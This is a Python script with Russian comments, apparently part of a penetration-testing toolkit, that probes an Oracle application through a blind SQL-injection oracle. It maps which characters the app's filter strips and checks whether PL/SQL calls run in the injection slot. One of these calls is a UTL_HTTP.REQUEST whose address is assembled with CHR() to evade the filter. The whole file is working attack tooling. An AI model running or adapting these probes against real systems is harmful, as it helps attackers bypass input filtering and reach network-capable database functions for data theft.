"""Фильтр приложения: какие символы вырезаются (F-14).

Исправленная версия. Первая версия сравнивала `LENGTH('a%sb')=2`, а длина
такого литерала — 3, поэтому «вырезается» показывалось для всех символов
сразу, включая `=`. Здесь ожидаемая длина — 3, и символ подставляется так,
чтобы литерал не менял длину.

Параллельно проверяется, что вызовы PL/SQL-функций в слоте инъекции
исполняются: контроль `UTL_RAW` (EXECUTE у PUBLIC, без побочных эффектов)
должен быть истинным.

Запуск: python3 tools/grp/filter_chars.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'filter_chars.json')

CHARS = ['/', ':', '%', '>', '<', '.', '-', '_', '=', '(', ')', ',', '|', '&',
         '#', '?', ';', '@', '$', '*', '+', '!', '~', '^', '{', '}', '[', ']',
         '\\', ' ', '"', "'"]

CALLS = [
    ('контроль: UTL_RAW, EXECUTE у PUBLIC',
     "UTL_RAW.LENGTH(UTL_RAW.CAST_TO_RAW('a'))=3"),
    ('контроль: несуществующий пакет',
     "SYS_STUB_FOR_ORDER.FOO() IS NULL"),
    ('UTL_HTTP.REQUEST, адрес собран через CHR',
     "UTL_HTTP.REQUEST('http'||CHR(47)||CHR(47)||'localhost'||CHR(58)||'1') IS NOT NULL"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Ожидаемая длина литерала — 3. Символ вырезается, если проба '
                 'даёт ложь при верной ожидаемой длине.'),
        'stripped': [],
        'kept': [],
        'calls': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    def check(ch):
        cond = "LENGTH('a%sb')=3" % ch
        return ch, probe(cond)

    with ThreadPoolExecutor(max_workers=3) as pool:
        for ch, value in pool.map(check, CHARS):
            if value is False:
                state['stripped'].append(ch)
                log('вырезается: %r' % ch)
            elif value is True:
                state['kept'].append(ch)
            save()

    def run_call(item):
        title, cond = item
        return title, probe(cond)

    with ThreadPoolExecutor(max_workers=2) as pool:
        for title, value in pool.map(run_call, CALLS):
            state['calls'].append({'probe': title, 'result': value})
            log('%-44s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
            save()
    log('вырезается: %s' % ' '.join(state['stripped']))
    log('сохранены: %s' % ' '.join(state['kept']))
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
